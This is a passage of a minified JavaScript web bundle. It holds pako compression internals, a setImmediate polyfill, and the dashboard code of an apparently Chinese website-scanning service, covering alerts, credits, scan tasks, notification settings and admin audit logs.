e;U--,B+=A[j++]<<L,L+=8}if((240&ae)==0){for(de=oe,ze=ae,Be=ne;ae=(_=d.distcode[Be+((B&(1<<de+ze)-1)>>de)])>>>16&255,ne=65535&_,!(de+(oe=_>>>24)<=L);){if(U===0)break e;U--,B+=A[j++]<<L,L+=8}B>>>=de,L-=de,d.back+=de}if(B>>>=oe,L-=oe,d.back+=oe,64&ae){E.msg="invalid distance code",d.mode=30;break}d.offset=ne,d.extra=15&ae,d.mode=24;case 24:if(d.extra){for(S=d.extra;L<S;){if(U===0)break e;U--,B+=A[j++]<<L,L+=8}d.offset+=B&(1<<d.extra)-1,B>>>=d.extra,L-=d.extra,d.back+=d.extra}if(d.offset>d.dmax){E.msg="invalid distance too far back",d.mode=30;break}d.mode=25;case 25:if(ie===0)break e;if(V=K-ie,d.offset>V){if((V=d.offset-V)>d.whave&&d.sane){E.msg="invalid distance too far back",d.mode=30;break}ge=V>d.wnext?(V-=d.wnext,d.wsize-V):d.wnext-V,V>d.length&&(V=d.length),re=d.window}else re=J,ge=$-d.offset,V=d.length;for(ie<V&&(V=ie),ie-=V,d.length-=V;J[$++]=re[ge++],--V;);d.length===0&&(d.mode=21);break;case 26:if(ie===0)break e;J[$++]=d.length,ie--,d.mode=21;break;case 27:if(d.wrap){for(;L<32;){if(U===0)break e;U--,B|=A[j++]<<L,L+=8}if(K-=ie,E.total_out+=K,d.total+=K,K&&(E.adler=d.check=d.flags?n(d.check,J,K,$-K):o(d.check,J,K,$-K)),K=ie,(d.flags?B:y(B))!==d.check){E.msg="incorrect data check",d.mode=30;break}L=B=0}d.mode=28;case 28:if(d.wrap&&d.flags){for(;L<32;){if(U===0)break e;U--,B+=A[j++]<<L,L+=8}if(B!==(4294967295&d.total)){E.msg="incorrect length check",d.mode=30;break}L=B=0}d.mode=29;case 29:N=1;break e;case 30:N=-3;break e;case 31:return-4;case 32:default:return v}return E.next_out=$,E.avail_out=ie,E.next_in=j,E.avail_in=U,d.hold=B,d.bits=L,(d.wsize||K!==E.avail_out&&d.mode<30&&(d.mode<27||H!==4))&&ee(E,E.output,E.next_out,K-E.avail_out)?(d.mode=31,-4):(te-=E.avail_in,K-=E.avail_out,E.total_in+=te,E.total_out+=K,d.total+=K,d.wrap&&K&&(E.adler=d.check=d.flags?n(d.check,J,K,E.next_out-K):o(d.check,J,K,E.next_out-K)),E.data_type=d.bits+(d.last?64:0)+(d.mode===12?128:0)+(d.mode===20||d.mode===15?256:0),(te==0&&K===0||H===4)&&N===p&&(N=-5),N)},r.inflateEnd=function(E){if(!E||!E.state)return v;var H=E.state;return H.window&&(H.window=null),E.state=null,p},r.inflateGetHeader=function(E,H){var d;return E&&E.state?(2&(d=E.state).wrap)==0?v:((d.head=H).done=!1,p):v},r.inflateSetDictionary=function(E,H){var d,A=H.length;return E&&E.state?(d=E.state).wrap!==0&&d.mode!==11?v:d.mode===11&&o(1,H,A,0)!==d.check?-3:ee(E,H,A,A)?(d.mode=31,-4):(d.havedict=1,p):v},r.inflateInfo="pako inflate (from Nodeca project)"},{"../utils/common":41,"./adler32":43,"./crc32":45,"./inffast":48,"./inftrees":50}],50:[function(i,s,r){var a=i("../utils/common"),o=[3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258,0,0],n=[16,16,16,16,16,16,16,16,17,17,17,17,18,18,18,18,19,19,19,19,20,20,20,20,21,21,21,21,16,72,78],l=[1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577,0,0],u=[16,16,16,16,17,17,18,18,19,19,20,20,21,21,22,22,23,23,24,24,25,25,26,26,27,27,28,28,29,29,64,64];s.exports=function(g,c,p,v,b,h,m,y){var x,w,I,C,P,M,D,F,W,ee=y.bits,E=0,H=0,d=0,A=0,J=0,j=0,$=0,U=0,ie=0,B=0,L=null,te=0,K=new a.Buf16(16),V=new a.Buf16(16),ge=null,re=0;for(E=0;E<=15;E++)K[E]=0;for(H=0;H<v;H++)K[c[p+H]]++;for(J=ee,A=15;1<=A&&K[A]===0;A--);if(A<J&&(J=A),A===0)return b[h++]=20971520,b[h++]=20971520,y.bits=1,0;for(d=1;d<A&&K[d]===0;d++);for(J<d&&(J=d),E=U=1;E<=15;E++)if(U<<=1,(U-=K[E])<0)return-1;if(0<U&&(g===0||A!==1))return-1;for(V[1]=0,E=1;E<15;E++)V[E+1]=V[E]+K[E];for(H=0;H<v;H++)c[p+H]!==0&&(m[V[c[p+H]]++]=H);if(M=g===0?(L=ge=m,19):g===1?(L=o,te-=257,ge=n,re-=257,256):(L=l,ge=u,-1),E=d,P=h,$=H=B=0,I=-1,C=(ie=1<<(j=J))-1,g===1&&852<ie||g===2&&592<ie)return 1;for(;;){for(D=E-$,W=m[H]<M?(F=0,m[H]):m[H]>M?(F=ge[re+m[H]],L[te+m[H]]):(F=96,0),x=1<<E-$,d=w=1<<j;b[P+(B>>$)+(w-=x)]=D<<24|F<<16|W|0,w!==0;);for(x=1<<E-1;B&x;)x>>=1;if(x!==0?(B&=x-1,B+=x):B=0,H++,--K[E]==0){if(E===A)break;E=c[p+m[H]]}if(J<E&&(B&C)!==I){for($===0&&($=J),P+=d,U=1<<(j=E-$);j+$<A&&!((U-=K[j+$])<=0);)j++,U<<=1;if(ie+=1<<j,g===1&&852<ie||g===2&&592<ie)return 1;b[I=B&C]=J<<24|j<<16|P-h|0}}return B!==0&&(b[P+B]=E-$<<24|64<<16|0),y.bits=J,0}},{"../utils/common":41}],51:[function(i,s,r){s.exports={2:"need dictionary",1:"stream end",0:"","-1":"file error","-2":"stream error","-3":"data error","-4":"insufficient memory","-5":"buffer error","-6":"incompatible version"}},{}],52:[function(i,s,r){var a=i("../utils/common"),o=0,n=1;function l(_){for(var T=_.length;0<=--T;)_[T]=0}var u=0,g=29,c=256,p=c+1+g,v=30,b=19,h=2*p+1,m=15,y=16,x=7,w=256,I=16,C=17,P=18,M=[0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0],D=[0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13],F=[0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,2,3,7],W=[16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15],ee=new Array(2*(p+2));l(ee);var E=new Array(2*v);l(E);var H=new Array(512);l(H);var d=new Array(256);l(d);var A=new Array(g);l(A);var J,j,$,U=new Array(v);function ie(_,T,q,Z,O){this.static_tree=_,this.extra_bits=T,this.extra_base=q,this.elems=Z,this.max_length=O,this.has_stree=_&&_.length}function B(_,T){this.dyn_tree=_,this.max_code=0,this.stat_desc=T}function L(_){return _<256?H[_]:H[256+(_>>>7)]}function te(_,T){_.pending_buf[_.pending++]=255&T,_.pending_buf[_.pending++]=T>>>8&255}function K(_,T,q){_.bi_valid>y-q?(_.bi_buf|=T<<_.bi_valid&65535,te(_,_.bi_buf),_.bi_buf=T>>y-_.bi_valid,_.bi_valid+=q-y):(_.bi_buf|=T<<_.bi_valid&65535,_.bi_valid+=q)}function V(_,T,q){K(_,q[2*T],q[2*T+1])}function ge(_,T){for(var q=0;q|=1&_,_>>>=1,q<<=1,0<--T;);return q>>>1}function re(_,T,q){var Z,O,G=new Array(m+1),Q=0;for(Z=1;Z<=m;Z++)G[Z]=Q=Q+q[Z-1]<<1;for(O=0;O<=T;O++){var X=_[2*O+1];X!==0&&(_[2*O]=ge(G[X]++,X))}}function oe(_){var T;for(T=0;T<p;T++)_.dyn_ltree[2*T]=0;for(T=0;T<v;T++)_.dyn_dtree[2*T]=0;for(T=0;T<b;T++)_.bl_tree[2*T]=0;_.dyn_ltree[2*w]=1,_.opt_len=_.static_len=0,_.last_lit=_.matches=0}function ae(_){8<_.bi_valid?te(_,_.bi_buf):0<_.bi_valid&&(_.pending_buf[_.pending++]=_.bi_buf),_.bi_buf=0,_.bi_valid=0}function ne(_,T,q,Z){var O=2*T,G=2*q;return _[O]<_[G]||_[O]===_[G]&&Z[T]<=Z[q]}function de(_,T,q){for(var Z=_.heap[q],O=q<<1;O<=_.heap_len&&(O<_.heap_len&&ne(T,_.heap[O+1],_.heap[O],_.depth)&&O++,!ne(T,Z,_.heap[O],_.depth));)_.heap[q]=_.heap[O],q=O,O<<=1;_.heap[q]=Z}function ze(_,T,q){var Z,O,G,Q,X=0;if(_.last_lit!==0)for(;Z=_.pending_buf[_.d_buf+2*X]<<8|_.pending_buf[_.d_buf+2*X+1],O=_.pending_buf[_.l_buf+X],X++,Z===0?V(_,O,T):(V(_,(G=d[O])+c+1,T),(Q=M[G])!==0&&K(_,O-=A[G],Q),V(_,G=L(--Z),q),(Q=D[G])!==0&&K(_,Z-=U[G],Q)),X<_.last_lit;);V(_,w,T)}function Be(_,T){var q,Z,O,G=T.dyn_tree,Q=T.stat_desc.static_tree,X=T.stat_desc.has_stree,se=T.stat_desc.elems,be=-1;for(_.heap_len=0,_.heap_max=h,q=0;q<se;q++)G[2*q]!==0?(_.heap[++_.heap_len]=be=q,_.depth[q]=0):G[2*q+1]=0;for(;_.heap_len<2;)G[2*(O=_.heap[++_.heap_len]=be<2?++be:0)]=1,_.depth[O]=0,_.opt_len--,X&&(_.static_len-=Q[2*O+1]);for(T.max_code=be,q=_.heap_len>>1;1<=q;q--)de(_,G,q);for(O=se;q=_.heap[1],_.heap[1]=_.heap[_.heap_len--],de(_,G,1),Z=_.heap[1],_.heap[--_.heap_max]=q,_.heap[--_.heap_max]=Z,G[2*O]=G[2*q]+G[2*Z],_.depth[O]=(_.depth[q]>=_.depth[Z]?_.depth[q]:_.depth[Z])+1,G[2*q+1]=G[2*Z+1]=O,_.heap[1]=O++,de(_,G,1),2<=_.heap_len;);_.heap[--_.heap_max]=_.heap[1],(function(pe,Me){var zt,Ue,Ct,ke,$t,yi,Ze=Me.dyn_tree,ln=Me.max_code,Vr=Me.stat_desc.static_tree,Gr=Me.stat_desc.has_stree,Xr=Me.stat_desc.extra_bits,dn=Me.stat_desc.extra_base,It=Me.stat_desc.max_length,Ut=0;for(ke=0;ke<=m;ke++)pe.bl_count[ke]=0;for(Ze[2*pe.heap[pe.heap_max]+1]=0,zt=pe.heap_max+1;zt<h;zt++)It<(ke=Ze[2*Ze[2*(Ue=pe.heap[zt])+1]+1]+1)&&(ke=It,Ut++),Ze[2*Ue+1]=ke,ln<Ue||(pe.bl_count[ke]++,$t=0,dn<=Ue&&($t=Xr[Ue-dn]),yi=Ze[2*Ue],pe.opt_len+=yi*(ke+$t),Gr&&(pe.static_len+=yi*(Vr[2*Ue+1]+$t)));if(Ut!==0){do{for(ke=It-1;pe.bl_count[ke]===0;)ke--;pe.bl_count[ke]--,pe.bl_count[ke+1]+=2,pe.bl_count[It]--,Ut-=2}while(0<Ut);for(ke=It;ke!==0;ke--)for(Ue=pe.bl_count[ke];Ue!==0;)ln<(Ct=pe.heap[--zt])||(Ze[2*Ct+1]!==ke&&(pe.opt_len+=(ke-Ze[2*Ct+1])*Ze[2*Ct],Ze[2*Ct+1]=ke),Ue--)}})(_,T),re(G,be,_.bl_count)}function f(_,T,q){var Z,O,G=-1,Q=T[1],X=0,se=7,be=4;for(Q===0&&(se=138,be=3),T[2*(q+1)+1]=65535,Z=0;Z<=q;Z++)O=Q,Q=T[2*(Z+1)+1],++X<se&&O===Q||(X<be?_.bl_tree[2*O]+=X:O!==0?(O!==G&&_.bl_tree[2*O]++,_.bl_tree[2*I]++):X<=10?_.bl_tree[2*C]++:_.bl_tree[2*P]++,G=O,be=(X=0)===Q?(se=138,3):O===Q?(se=6,3):(se=7,4))}function N(_,T,q){var Z,O,G=-1,Q=T[1],X=0,se=7,be=4;for(Q===0&&(se=138,be=3),Z=0;Z<=q;Z++)if(O=Q,Q=T[2*(Z+1)+1],!(++X<se&&O===Q)){if(X<be)for(;V(_,O,_.bl_tree),--X!=0;);else O!==0?(O!==G&&(V(_,O,_.bl_tree),X--),V(_,I,_.bl_tree),K(_,X-3,2)):X<=10?(V(_,C,_.bl_tree),K(_,X-3,3)):(V(_,P,_.bl_tree),K(_,X-11,7));G=O,be=(X=0)===Q?(se=138,3):O===Q?(se=6,3):(se=7,4)}}l(U);var R=!1;function S(_,T,q,Z){K(_,(u<<1)+(Z?1:0),3),(function(O,G,Q,X){ae(O),te(O,Q),te(O,~Q),a.arraySet(O.pending_buf,O.window,G,Q,O.pending),O.pending+=Q})(_,T,q)}r._tr_init=function(_){R||((function(){var T,q,Z,O,G,Q=new Array(m+1);for(O=Z=0;O<g-1;O++)for(A[O]=Z,T=0;T<1<<M[O];T++)d[Z++]=O;for(d[Z-1]=O,O=G=0;O<16;O++)for(U[O]=G,T=0;T<1<<D[O];T++)H[G++]=O;for(G>>=7;O<v;O++)for(U[O]=G<<7,T=0;T<1<<D[O]-7;T++)H[256+G++]=O;for(q=0;q<=m;q++)Q[q]=0;for(T=0;T<=143;)ee[2*T+1]=8,T++,Q[8]++;for(;T<=255;)ee[2*T+1]=9,T++,Q[9]++;for(;T<=279;)ee[2*T+1]=7,T++,Q[7]++;for(;T<=287;)ee[2*T+1]=8,T++,Q[8]++;for(re(ee,p+1,Q),T=0;T<v;T++)E[2*T+1]=5,E[2*T]=ge(T,5);J=new ie(ee,M,c+1,p,m),j=new ie(E,D,0,v,m),$=new ie(new Array(0),F,0,b,x)})(),R=!0),_.l_desc=new B(_.dyn_ltree,J),_.d_desc=new B(_.dyn_dtree,j),_.bl_desc=new B(_.bl_tree,$),_.bi_buf=0,_.bi_valid=0,oe(_)},r._tr_stored_block=S,r._tr_flush_block=function(_,T,q,Z){var O,G,Q=0;0<_.level?(_.strm.data_type===2&&(_.strm.data_type=(function(X){var se,be=4093624447;for(se=0;se<=31;se++,be>>>=1)if(1&be&&X.dyn_ltree[2*se]!==0)return o;if(X.dyn_ltree[18]!==0||X.dyn_ltree[20]!==0||X.dyn_ltree[26]!==0)return n;for(se=32;se<c;se++)if(X.dyn_ltree[2*se]!==0)return n;return o})(_)),Be(_,_.l_desc),Be(_,_.d_desc),Q=(function(X){var se;for(f(X,X.dyn_ltree,X.l_desc.max_code),f(X,X.dyn_dtree,X.d_desc.max_code),Be(X,X.bl_desc),se=b-1;3<=se&&X.bl_tree[2*W[se]+1]===0;se--);return X.opt_len+=3*(se+1)+5+5+4,se})(_),O=_.opt_len+3+7>>>3,(G=_.static_len+3+7>>>3)<=O&&(O=G)):O=G=q+5,q+4<=O&&T!==-1?S(_,T,q,Z):_.strategy===4||G===O?(K(_,2+(Z?1:0),3),ze(_,ee,E)):(K(_,4+(Z?1:0),3),(function(X,se,be,pe){var Me;for(K(X,se-257,5),K(X,be-1,5),K(X,pe-4,4),Me=0;Me<pe;Me++)K(X,X.bl_tree[2*W[Me]+1],3);N(X,X.dyn_ltree,se-1),N(X,X.dyn_dtree,be-1)})(_,_.l_desc.max_code+1,_.d_desc.max_code+1,Q+1),ze(_,_.dyn_ltree,_.dyn_dtree)),oe(_),Z&&ae(_)},r._tr_tally=function(_,T,q){return _.pending_buf[_.d_buf+2*_.last_lit]=T>>>8&255,_.pending_buf[_.d_buf+2*_.last_lit+1]=255&T,_.pending_buf[_.l_buf+_.last_lit]=255&q,_.last_lit++,T===0?_.dyn_ltree[2*q]++:(_.matches++,T--,_.dyn_ltree[2*(d[q]+c+1)]++,_.dyn_dtree[2*L(T)]++),_.last_lit===_.lit_bufsize-1},r._tr_align=function(_){K(_,2,3),V(_,w,ee),(function(T){T.bi_valid===16?(te(T,T.bi_buf),T.bi_buf=0,T.bi_valid=0):8<=T.bi_valid&&(T.pending_buf[T.pending++]=255&T.bi_buf,T.bi_buf>>=8,T.bi_valid-=8)})(_)}},{"../utils/common":41}],53:[function(i,s,r){s.exports=function(){this.input=null,this.next_in=0,this.avail_in=0,this.total_in=0,this.output=null,this.next_out=0,this.avail_out=0,this.total_out=0,this.msg="",this.state=null,this.data_type=2,this.adler=0}},{}],54:[function(i,s,r){(function(a){(function(o,n){if(!o.setImmediate){var l,u,g,c,p=1,v={},b=!1,h=o.document,m=Object.getPrototypeOf&&Object.getPrototypeOf(o);m=m&&m.setTimeout?m:o,l={}.toString.call(o.process)==="[object process]"?function(I){process.nextTick(function(){x(I)})}:(function(){if(o.postMessage&&!o.importScripts){var I=!0,C=o.onmessage;return o.onmessage=function(){I=!1},o.postMessage("","*"),o.onmessage=C,I}})()?(c="setImmediate$"+Math.random()+"$",o.addEventListener?o.addEventListener("message",w,!1):o.attachEvent("onmessage",w),function(I){o.postMessage(c+I,"*")}):o.MessageChannel?((g=new MessageChannel).port1.onmessage=function(I){x(I.data)},function(I){g.port2.postMessage(I)}):h&&"onreadystatechange"in h.createElement("script")?(u=h.documentElement,function(I){var C=h.createElement("script");C.onreadystatechange=function(){x(I),C.onreadystatechange=null,u.removeChild(C),C=null},u.appendChild(C)}):function(I){setTimeout(x,0,I)},m.setImmediate=function(I){typeof I!="function"&&(I=new Function(""+I));for(var C=new Array(arguments.length-1),P=0;P<C.length;P++)C[P]=arguments[P+1];var M={callback:I,args:C};return v[p]=M,l(p),p++},m.clearImmediate=y}function y(I){delete v[I]}function x(I){if(b)setTimeout(x,0,I);else{var C=v[I];if(C){b=!0;try{(function(P){var M=P.callback,D=P.args;switch(D.length){case 0:M();break;case 1:M(D[0]);break;case 2:M(D[0],D[1]);break;case 3:M(D[0],D[1],D[2]);break;default:M.apply(n,D)}})(C)}finally{y(I),b=!1}}}}function w(I){I.source===o&&typeof I.data=="string"&&I.data.indexOf(c)===0&&x(+I.data.slice(c.length))}})(typeof self>"u"?a===void 0?this:a:self)}).call(this,typeof Wt<"u"?Wt:typeof self<"u"?self:typeof window<"u"?window:{})},{}]},{},[10])(10)})})(wi)),wi.exports}var ha=va();const ma=ga(ha);function Vi(e){e=e||1;let t=document.getElementById("alerts-list");t&&(t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取告警...</div>',Un(e,20,!1).then(function(i){let s=i.alerts||[];if(s.length===0){t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">暂无告警记录</div>',document.getElementById("alerts-pagination").style.display="none";return}let r="";s.forEach(function(a){let o=!!a.is_read,n="";a.alert_type==="high_risk_found"||a.alert_type==="monitor_down"?n='<span style="background:var(--danger);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">高危</span>':a.alert_type==="score_drop"?n='<span style="background:var(--warning);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">评分下降</span>':a.alert_type==="scan_complete"&&(n='<span style="background:var(--success);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">完成</span>'),r+='<div class="menu-item" style="margin-bottom:8px;opacity:'+(o?"0.7":"1")+'">',r+='<div style="flex:1">',r+='<div style="font-weight:600;font-size:14px">'+k(a.title||a.message||"告警")+n+"</div>",r+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px">'+k(a.created_at||"")+"</div>",r+='<div style="font-size:13px;color:var(--text);margin-top:4px">'+k(a.message||"")+"</div>",r+="</div>",o||(r+='<button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px;margin-left:8px;white-space:nowrap" onclick="markAlertRead('+a.id+', event)">标记已读</button>'),r+="</div>"}),t.innerHTML=r,document.getElementById("alerts-pagination").style.display="none",lt()}).catch(function(i){t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">'+(ye(i)?"登录后可查看告警记录":"读取失败")+"</div>"}))}function ba(e,t){t&&t.stopPropagation(),qn(e).then(function(i){i.success&&(Vi(),lt())}).catch(function(i){ve(i,"标记已读失败")})}function ya(){Un(1,100,!1).then(function(e){let i=(e.alerts||[]).filter(function(r){return!r.is_read});if(i.length===0){z("没有未读告警");return}let s=0;i.forEach(function(r){qn(r.id).then(function(){s++,s>=i.length&&(Vi(),lt(),z("已全部标记为已读"))}).catch(function(a){ve(a,"标记已读失败")})})}).catch(function(e){ve(e,"标记已读失败")})}function lt(){if(!le()){let e=document.getElementById("nav-alert-badge");e&&(e.style.display="none");return}Bs().then(function(e){let t=document.getElementById("nav-alert-badge");if(!t)return;let i=e.unread_count||0;i>0?(t.textContent=i>99?"99+":i,t.style.display="inline-block"):t.style.display="none"}).catch(function(){let e=document.getElementById("nav-alert-badge");e&&(e.style.display="none")})}function xa(e){let t=document.getElementById("notify-email-input"),i=document.getElementById("notify-webhook-input"),s=document.getElementById("notify-threshold-select");t&&(t.value=e.email||""),i&&(i.value=e.webhook||""),s&&(s.value=e.threshold||"high")}function wa(){le()&&gs().then(function(e){!e||!e.success||xa(e)}).catch(function(e){if(ye(e)){z("登录后可查看通知设置","warn");return}z("读取通知设置失败: "+(e.message||"网络错误"),"error")})}function ka(){if(!le()){z("请先登录后再保存通知设置","warn");return}let e=(document.getElementById("notify-email-input")||{}).value||"",t=(document.getElementById("notify-webhook-input")||{}).value||"",i=(document.getElementById("notify-threshold-select")||{}).value||"high";vs({email:e.trim(),webhook:t.trim(),threshold:i}).then(function(s){if(s&&s.success){z("通知设置已保存","success");return}z(s&&(s.error||s.detail)||"保存失败","error")}).catch(function(s){z(ye(s)?"登录已过期，请重新登录后再保存":"保存失败: "+(s.message||"网络错误"),"error")})}function _a(e){let t=document.getElementById("auth-guest"),i=document.getElementById("auth-register"),s=document.getElementById("auth-reset"),r=document.getElementById("auth-logged");t&&(t.style.display="block"),i&&(i.style.display="none"),s&&(s.style.display="none"),r&&(r.style.display="none")}function Ai(e){if(e==null)return"--";let t=parseInt(e,10);return isNaN(t)?String(e):t.toLocaleString("zh-CN")}function je(){return le()?us().then(function(e){let t=e&&e.success&&e.data&&typeof e.data.credits=="number"?e.data.credits:e&&typeof e.credits=="number"?e.credits:null;xi("user-credits","额度："+Ai(t));let i=document.getElementById("credits-balance");return i&&(i.textContent=Ai(t)),t}).catch(function(){xi("user-credits","额度：--")}):(xi("user-credits","额度：--"),Promise.resolve(null))}function Gi(e){e=parseInt(e,10)||1;let t=10,i=(e-1)*t,s=document.getElementById("credits-usage-list");if(s){if(!le()){s.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">登录后可查看额度明细</div>',$e("credits-pagination","none");return}s.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取使用记录...</div>',je(),fs(t,i).then(function(r){let a=r&&r.data&&r.data.logs||r&&r.logs||[],o=r&&r.data&&r.data.total||r&&r.total||a.length,n=r&&r.meta||{},l=n.limit||t,u=n.offset||i,g=Math.floor(u/l)+1,c=Math.max(1,Math.ceil(o/l));Sa(a),$i("credits-pagination",g,c,function(p){Gi(p)}),$e("credits-pagination",c>1?"flex":"none")}).catch(function(r){s&&(s.innerHTML=ye(r)?'<div style="text-align:center;padding:20px;color:var(--text-secondary)">登录后可查看额度明细</div>':'<div style="text-align:center;padding:20px;color:var(--danger)">读取使用记录失败</div>')})}}function Sa(e){let t=document.getElementById("credits-usage-list");if(!t)return;if(!e||e.length===0){t.innerHTML='<div style="text-align:center;padding:24px;color:var(--text-secondary)">近 30 天内没有额度变动记录</div>';return}let i='<div style="display:flex;flex-direction:column;gap:8px">';e.forEach(function(s){let r=Qr(s),a=r<0?"var(--danger)":"var(--success)",o=(r>0?"+":"")+r;i+='<div style="display:flex;align-items:center;justify-content:space-between;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px">',i+="<div>",i+='<div style="font-size:13px;font-weight:600">'+k(Yr(s.action))+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">'+li(s.created_at)+"</div>",i+="</div>",i+='<div style="text-align:right">',i+='<div style="font-size:13px;font-weight:700;color:'+a+'">'+o+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">余额 '+Ai(s.balance_after)+"</div>",i+="</div></div>"}),i+="</div>",t.innerHTML=i}function ir(){let e=document.getElementById("scan-task-list");e&&ms().then(function(t){let i=t&&t.tasks||[];if(!i.length){e.innerHTML='<div class="card-desc">暂无扫描任务</div>';return}e.innerHTML=i.map(function(s){let r=s.status||"pending",a=r==="paused"?'<button class="btn btn-secondary" data-task-action="resume" data-task-id="'+k(s.task_id)+'">恢复</button>':r==="pending"?'<button class="btn btn-secondary" data-task-action="pause" data-task-id="'+k(s.task_id)+'">暂停</button>':"";return["pending","paused","running"].includes(r)&&(a+=' <button class="btn btn-danger" data-task-action="cancel" data-task-id="'+k(s.task_id)+'">取消</button>'),["failed","timeout"].includes(r)&&(a+=' <button class="btn btn-secondary" data-task-action="retry" data-task-id="'+k(s.task_id)+'">重试</button>'),'<div style="display:flex;justify-content:space-between;gap:10px;align-items:center;padding:10px;border-bottom:1px solid var(--border)"><div><strong>'+k(s.url||"-")+'</strong><div class="card-desc">'+k(r)+" · "+k(s.task_id||"")+"</div></div><div>"+a+"</div></div>"}).join("")}).catch(function(t){e.innerHTML=ye(t)?'<div class="card-desc">登录后可查看扫描任务</div>':'<div class="auth-form-error">'+k(t.message||"任务读取失败")+"</div>"})}document.addEventListener("click",function(e){let t=e.target&&e.target.closest("[data-task-action]");if(!t)return;let i=t.dataset.taskAction;(i==="pause"?bs:i==="resume"?ys:i==="retry"?ws:xs)(t.dataset.taskId).then(ir).catch(function(r){ve(r,r.message||"任务操作失败")})});function it(){let e=document.getElementById("admin-audit-logs"),t=document.getElementById("admin-email-logs"),i=document.getElementById("admin-audit-summary");e&&(e.innerHTML='<div class="loading">正在读取操作日志...</div>'),t&&(t.innerHTML='<div class="loading">正在读取邮件日志...</div>');let s={username:(document.getElementById("admin-log-username")||{}).value||"",resource_id:(document.getElementById("admin-log-target")||{}).value||"",action:(document.getElementById("admin-log-action")||{}).value||"",resource_type:(document.getElementById("admin-log-resource-type")||{}).value||"",status:(document.getElementById("admin-log-status")||{}).value||""},r=Number((document.getElementById("admin-log-days")||{}).value||30),a=(document.getElementById("admin-user-query")||{}).value||"",o=(document.getElementById("admin-user-role")||{}).value||"",n=(document.getElementById("admin-user-active")||{}).value||"";Promise.all([Ms(50,0,"",s),Hs(),Rs(),Fs(r),js(a,o,n)]).then(function(l){let u=l[0]&&l[0].data&&l[0].data.logs||[],g=l[1]&&l[1].data&&l[1].data.logs||[],c=l[2]&&l[2].data||{},p=l[3]&&l[3].data||{},v=l[4]&&l[4].data&&l[4].data.users||[];i&&(i.innerHTML=za(c));let b=document.getElementById("admin-dashboard-stats");b&&(b.innerHTML=Ca(p)),e&&(e.innerHTML=mn(u,"action")),t&&(t.innerHTML=mn(g,"email_type"));let h=document.getElementById("admin-user-list");h&&(h.innerHTML=Ea(v))}).catch(function(l){let u=ye(l)?"登录已过期，请重新登录后查看审计日志":k(l.message||"日志读取失败");e&&(e.innerHTML='<div class="auth-form-error">'+u+"</div>"),t&&(t.innerHTML='<div class="auth-form-error">'+u+"</div>")})}function Ea(e){return e.length?'<div style="display:grid;gap:8px">'+e.map(function(t){let i=["admin","user"].map(function(s){return'<option value="'+s+'"'+(t.system_role===s?" selected":"")+">"+(s==="admin"?"系统管理员":"普通用户")+"</option>"}).join("");return'<div style="display:grid;grid-template-columns:minmax(120px,1fr) minmax(150px,1fr) 110px 90px;gap:8px;align-items:center;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px"><div><strong>'+k(t.username||"-")+'</strong><div class="card-desc">#'+k(String(t.id))+" · "+k(t.created_at||"")+"</div></div><div>"+k(t.email||t.phone||"未填写联系方式")+'<div class="card-desc">积分 '+k(String(t.credits||0))+'</div></div><select data-admin-system-role="'+k(String(t.id))+'">'+i+'</select><button class="btn '+(t.is_active?"btn-danger":"btn-secondary")+'" data-admin-user-active="'+k(String(t.id))+'" data-next-active="'+(t.is_active?"0":"1")+'">'+(t.is_active?"停用":"启用")+"</button></div>"}).join("")+"</div>":'<div class="card-desc">没有匹配的用户</div>'}function za(e){let t=e.by_action||[],i=t.slice(0,8).map(function(s){let r=Math.max(4,Math.round(s.count/Math.max(1,t[0]&&t[0].count||1)*100));return'<div style="display:grid;grid-template-columns:130px 1fr 42px;gap:8px;align-items:center;font-size:12px;margin-top:7px"><span>'+k(s.action||"-")+'</span><span style="height:7px;background:var(--border);border-radius:4px;overflow:hidden"><i style="display:block;width:'+r+'%;height:100%;background:var(--primary)"></i></span><strong>'+k(String(s.count||0))+"</strong></div>"}).join("");return'<div style="padding:12px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><strong>操作统计</strong><div style="font-size:22px;margin-top:5px">'+k(String(e.total||0))+'<small style="font-size:12px;color:var(--text-secondary);margin-left:6px">条审计记录</small></div>'+(i||'<div class="card-desc">暂无统计数据</div>')+"</div>"}function Ca(e){let t=e.scans||{},i=e.findings||{},s=e.tasks||{},r=(t.by_day||[]).slice(-14),a=Math.max(1,...r.map(function(c){return Number(c.count||0)})),o=r.map(function(c){let p=Math.max(5,Math.round(Number(c.count||0)/a*72));return'<div title="'+k((c.date||"")+": "+(c.count||0))+'" style="flex:1;min-width:12px;height:78px;display:flex;align-items:flex-end;justify-content:center"><i style="display:block;width:70%;height:'+p+'px;background:var(--primary);border-radius:2px 2px 0 0"></i></div>'}).join(""),n=(i.by_severity||[]).slice(0,6).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+k(c.severity||"-")+" "+k(String(c.count||0))+"</span>"}).join(""),l=(t.by_risk||[]).slice(0,5).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">风险 '+k(c.risk||"-")+" "+k(String(c.count||0))+"</span>"}).join(""),u=(s.by_status||[]).slice(0,6).map(function(c){return'<span style="padding:4px 